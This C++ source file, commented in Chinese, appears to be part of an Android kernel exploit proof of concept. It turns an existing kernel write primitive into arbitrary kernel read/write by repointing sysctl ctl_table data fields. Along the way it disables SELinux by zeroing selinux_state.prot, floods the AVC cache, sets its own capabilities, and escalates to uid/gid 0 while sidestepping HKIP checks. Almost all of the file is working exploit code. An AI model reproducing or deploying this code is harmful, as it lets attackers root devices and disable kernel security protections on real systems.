#include "prim2.h"
#include <cstring>
#include "../tools.h"
#include "fcntl.h"
#include "../const.h"
#include "../selinux/const.h"
#include <sys/socket.h>
#include <netinet/in.h>
#include <fstream>
#include <unistd.h>
#include <asm-generic/unistd.h>
using std::cout, std::hex, std::dec, std::string, std::ifstream;
void Prim2::read_rt(unsigned long addr, std::vector<unsigned long> &data, unsigned long n, bool quiet) {
    Print print("零寄生读");
    std::lock_guard lg(rw_mtx);
    //相比Prim类，此原语不耗槽、无寄生写，所以无需保存上次读的地址节约槽（反而增加代码复杂度）
    write_rt_nolock(LINK_TCPMEM_DATA+slide, addr, print, quiet);
    data = get_api(n);
}

void Prim2::write_rt(unsigned long addr, unsigned long val, bool quiet) {
    Print print("零寄生写");
    std::lock_guard lg(rw_mtx);
    write_rt_nolock(addr, val, print, quiet);
}

Prim2::Prim2() {
    Print print("Prim2构造");
    //HKIP不检查进程CAP_SETGID/SETUID，且通过系统调用修改自己的gid和uid会加入白名单，不杀
    //val寄生写落在+0x7e0，槽区结束点在+0x7b0 (如有更改见const.h)，真符号在+0x7f8，安全
    //val低位是0xe0，即0b1110'0000，bit6/7对应CAP_SETGID/SETUID
    print("设置自己的CAP");
    if (parent_task_cred == 0) {
        print("还没设置自己的task_struct.cred指针(全局变量parent_task == 0)，请先设置再构造");
        exit(1);
    }
    write_1_rt(parent_task_cred + 0x38, LINK_LOCK_START + 0xFE0 + slide);

    print("备份prot原值");
    std::vector<unsigned long> data;
    Prim::getInstance().read_rt(LINK_SELINUX_STATE + slide, data, 104/8, 0);
    unsigned long prot_bak = data[1];
    //寄生写落bool checkreqprot，把原本的false变成true。用零写修复。
    Prim::getInstance().write_rt(LINK_SELINUX_STATE + slide, 0, 2);
    print("自指user_reserve_kbytes.data");
    //踩maxlen和mode，实测构造时无影响，构造完成后修复
    // struct ctl_table {
    //     const char  *              procname;             /*     0     8 */
    //     void *                     data;                 /*     8     8 */
    //     int                        maxlen;               /*    16     4 */
    //     umode_t                    mode;                 /*    20     2 */
    //     /* XXX 2 bytes hole, try to pack */
    // ···
    // };
    // 大小：64
    //定义在kernel/sysctl.c 的 .procname = "user_reserve_kbytes" 附近
    Prim::getInstance().write_rt(LINK_UserReserveKbytes_DATA + slide, LINK_UserReserveKbytes_DATA + slide, 1);
    print("把avc节点上限设置为0（原值512）");
    //写avc.avc_cache_threshold
    // struct selinux_state {
    //     bool                       checkreqprot;         /*     0     1 */
    //     struct selinux_prot *      prot;                 /*     8     8 */
    //     bool                       policycap[7];         /*    16     7 */
    //     bool                       android_netlink_route; /*    23     1 */
    //     bool                       android_netlink_getneigh; /*    24     1 */
    //     struct page *              status_page;          /*    32     8 */
    //     struct mutex               status_lock;          /*    40    56 */
    //     struct selinux_avc *       avc;                  /*    96     8 */
    //     struct selinux_policy *    policy;               /*   104     8 */
    //     struct mutex               policy_mutex;         /*   112    56 */
    //     大小：168
    // };
    Prim::getInstance().write_rt(data[12], 0, 2);

    print("即将把prot写成0，在写回原值前设备屏幕卡死、刷WARN是正常现象，如果持续卡死，长按音量+-电源键强制重启");
    //最终内核会判断SELinux未初始化->全局allow
    //等价于4.19的initialized = 0，5.10只保护initialized，不保护prot
    //在写回prot原值前不要用Prim类，DELTA在WARN刷屏下抖动严重->消费不在窗口->panic
    Prim::getInstance().write_rt(LINK_SELINUX_STATE + 8 + slide, 0, 2);
    print("用系统调用清avc，避免命中旧节点拦截setuid");
    //在5.10源码中，selinux拦截先看缓存，未命中才看是否初始化
    //红黑树原语可能会触发setuid相关操作的deny avc插入，必须先清空avc
    clear_avc();
    print("设置自己的uid，gid");
    //用syscall，不要走POSIX，不然会改子线程
    if (syscall(__NR_setuid, 0) < 0 || geteuid() != 0) {
        print("setuid失败或euid没改过来，errno = ",strerror(errno)," euid = ",geteuid());
        exit(1);
    }
    if (syscall(__NR_setgid, 0) < 0 || getgid() != 0) {
        print("setgid失败或gid没改过来，errno = ",strerror(errno)," gid = ",getgid());
        exit(1);
    }
    print("让user.data指到admin.data");
    //此时需要prot = 0、已清avc (SELinux失效) + uid = 0 (过open/write检查)
    //内核源码中写道，该文件不检查capabilities，且有意忽略CAP_OVERRIDE，只需uid = 0
    fd_user = open(PATH_USER, O_WRONLY);
    if (fd_user < 0) {
        print("打开",PATH_USER,"失败：",strerror(errno));
        exit(1);
    }
    fd_admin = open(PATH_ADMIN, O_WRONLY);
    if (fd_user < 0) {
        print("打开",PATH_ADMIN,"失败：",strerror(errno));
        exit(1);
    }
    {
        auto s = ultohex(LINK_AdminReserveKbytes_DATA + slide, true);//必须写0x前缀，内核才认16进制
        auto rc = pwrite(fd_user,
        s.c_str(), s.size(), 0);
        if (rc < 0) {
            print("用pwrite()使user.data = &admin.data失败：",strerror(errno));
            exit(1);
        }
    }
    //此时已构造完成，可调用成员函数
    print("恢复prot，此时屏幕响应应恢复正常");
    write_rt(LINK_SELINUX_STATE+8+slide, prot_bak);
    print("修复user.data自指寄生写");
    //顺便设权为0666，注意内核帮我们转成小端
    write_rt(LINK_UserReserveKbytes_DATA+8+slide, 0x000001b6'00000008);
    write_rt(LINK_AdminReserveKbytes_DATA+8+slide, 0x000001b6'00000008);
    print("修复avc缓存上限");
    // struct selinux_avc {
    //     unsigned int               avc_cache_threshold;  /*     0     4 */
    //     /* XXX 4 bytes hole, try to pack */
    //···
    //}
    //这是恰好512：0x00000000'00000200，写进去的是字符串，内核转小端 = 0x00200000'00000000，低4字节正好是512
    write_rt(data[12], 512);
    print("零寄生写原语构建完成");
}

Prim2::~Prim2() {
    close(fd_user);
    close(fd_admin);
}

void Prim2::close_leak_fds() {
    if (fd_user >= 0) { close(fd_user); fd_user = -1; }
    if (fd_admin >= 0) { close(fd_admin); fd_admin = -1; }
}

void Prim2::check_addr(unsigned long addr) {
    if (getenv("SKIP_ADDR_GUARD")) return;
    Print print("check_addr");
    if (addr == LINK_UserReserveKbytes_DATA + slide || addr == LINK_AdminReserveKbytes_DATA + slide) {
        print("不能写原语自己的字段");
        exit(1);
    }
    if (addr % 8 != 0) {
        print("addr不是8字节对齐");
        exit(1);
    }
    //Prim::check_addr()同款约束
    cout << hex;
    const unsigned long data_start = LINK_DATA_START + slide, data_end = LINK_DATA_END + slide;
    auto in = [](unsigned long a, unsigned long n, unsigned long lo, unsigned long hi) {
        return a >= lo && a + n <= hi;
    };
    auto writable = [&](unsigned long a, unsigned long n) {
        return in(a, n, data_start, data_end) ||
               in(a, n, LINK_LINEAR_START, LINK_LINEAR_END);
    };
    if (!writable(addr, 8)) {
        print("addr=",addr," 不在可写的内核数据段/线性映射内");
        print("data_start = ", data_start," data_end = ", data_end);
        exit(1);
    }
    cout << dec;
}

void Prim2::write_rt_nolock(unsigned long addr, unsigned long val, Print &print, bool quiet) {
    if (!quiet) print("===== addr = ",ultohex(addr, true)," val = ",ultohex(val, true));
    check_addr(addr);
    {
        auto s = ultohex(addr, true);//必须写0x前缀，内核才认16进制
        auto rc = pwrite(fd_user, s.c_str(), s.size(), 0);
        if (rc < 0) {
            print("用pwrite()使*admin.data = addr失败：",strerror(errno));
            exit(1);
        }
    }
    {
        auto s = ultohex(val, true);//必须写0x前缀，内核才认16进制
        auto rc = pwrite(fd_admin, s.c_str(), s.size(), 0);
        if (rc < 0) {
            print("用pwrite()使*addr = val失败：",strerror(errno));
            exit(1);
        }
    }
    if (!quiet) print("##### 结束");
}

void Prim2::clear_avc() {
    //此时已把avc缓存上限avc.avc_cache_threshold写成0，原值512
    //这样每次插入都触发清缓存，内核一次清16个，至少要清512 / 16 = 32次
    //下面有19+17 = 36次
    static constexpr int SOCK_KEYS[][3] = {
        {AF_UNIX,   SOCK_STREAM,     0},
        {AF_UNIX,   SOCK_DGRAM,      0},
        {AF_UNIX,   SOCK_SEQPACKET,  0},
        {AF_INET,   SOCK_STREAM,     0},
        {AF_INET,   SOCK_DGRAM,      0},
        {AF_INET,   SOCK_DGRAM,      IPPROTO_ICMP},
        {AF_INET,   SOCK_RAW,        IPPROTO_ICMP},
        {AF_INET,   SOCK_DCCP,       0},
        {AF_INET,   SOCK_STREAM,     IPPROTO_SCTP},
        {AF_INET6,  SOCK_STREAM,     0},
        {AF_INET6,  SOCK_DGRAM,      0},
        {AF_INET6,  SOCK_DGRAM,      IPPROTO_ICMPV6},
        {AF_PACKET, SOCK_RAW,        0},
        {AF_PPPOX,  SOCK_DGRAM,      1},
        {AF_VSOCK,  SOCK_STREAM,     0},
        {AF_ALG,    SOCK_SEQPACKET,  0},
        {AF_NFC,    SOCK_STREAM,     0},
        {AF_TIPC,   SOCK_RDM,        0},
        {AF_KCM,    SOCK_SEQPACKET,  0},
    };
    static constexpr int NL_PROTOS[] = {0, 1, 4, 5, 6, 7, 8, 9, 10, 11, 12, 14, 15, 16, 18, 20, 21};
    string line[3];
    ifstream ifs("/sys/fs/selinux/avc/hash_stats");
    cout << "清缓存前：\n";
    for (auto &e : line) {
        getline(ifs, e);
        cout << e << '\n';
    }
    for (auto &e: SOCK_KEYS) {
        auto fd = socket(e[0], e[1], e[2]);
        if (fd > 0) close(fd);
    }
    for (auto &e: NL_PROTOS) {
        auto fd = socket(AF_NETLINK, SOCK_RAW, e);
        if (fd > 0) close(fd);
    }
    ifs = ifstream("/sys/fs/selinux/avc/hash_stats");
    cout << "清缓存后（数量应显著减少，否则说明avc清理失败->setuid可能命中deny avc节点）：\n";
    for (auto &e : line) {
        getline(ifs, e);
        cout << e << '\n';
    }
}


// ===== 收尾还原（默认在 POC 第 8 步、exec --verify 之前调用；XYAO_KEEP_LEAK=1 时跳过） =====
// 原值读自 assets/boot251/vmlinux.elf（链接地址；运行时 +0x80000 + slide）。
// 结果：user/admin 两个 ctl_table 完全恢复原样；tcp_mem 的 data 指针最后停在 A（admin data 字段）。
// —— 由 user.data→admin.data 互指结构决定（状态搜索说没有「全恢复」的 pwrite 序列）；
//    此时 tcp_mem 仍 0644、maxlen=24 → 只是读会显示 6 个 u32（含内核指针）；写已不可为。
void Prim2::cleanup_leak() {
    Print print("cleanup");
    const unsigned long SH = slide + 0x80000UL;   // SHIFT_ALL 的固定 misalignment
    const unsigned long U  = LINK_UserReserveKbytes_DATA + slide; // user ctl_table 的 .data 字段地址
    const unsigned long A  = LINK_AdminReserveKbytes_DATA + slide;
    const unsigned long T  = LINK_TCPMEM_DATA + slide;
    const unsigned long Pu = 0xffffffc012f859e0UL + SH;  // 原 user_reserve_kbytes 变量
    const unsigned long Pa = 0xffffffc012f859e8UL + SH;  // 原 admin_reserve_kbytes 变量
    constexpr unsigned long MODE_644 = 0x1a4UL << 32;    // mode 在 qword 的高 32 位

    auto pw = [&](int fd, unsigned long v) -> bool {
        std::string s = ultohex(v, true);
        ssize_t rc = pwrite(fd, s.data(), s.size(), 0);
        if (rc < 0) { print("cleanup pwrite fd=", fd, " ", strerror(errno)); return false; }
        return true;
    };

    print("cleanup: 还原 maxlen/mode ...");
    write_rt(U + 8, 8UL | MODE_644);
    write_rt(A + 8, 8UL | MODE_644);
    write_rt(T + 8, 24UL | MODE_644);

    int fd_tcp = open("/proc/sys/net/ipv4/tcp_mem", O_WRONLY);
    if (fd_tcp < 0) { print("cleanup: open tcp_mem 失败 ", strerror(errno)); return; }

    // pwrite 序列（状态搜索求得的 5 步；u=user.data 字段, a=admin.data 字段, t=tcp_mem.data 字段）
    pw(fd_user, U);   // a := U
    pw(fd_admin, T);  // u := T
    pw(fd_user, A);   // t := A
    pw(fd_admin, Pu); // u := Pu  → user_reserve 恢复
    pw(fd_tcp, Pa);   // a := Pa  → admin_reserve 恢复

    // 两个 sysctl 的值也写回默认值（原值 131072 / 8192）
    pw(fd_user, 0x20000UL);
    pw(fd_admin, 0x2000UL);
    close(fd_tcp);
    print("cleanup 完成: user/admin 已恢复；tcp_mem.data 仍 = A（只读泄漏仅存）");
}
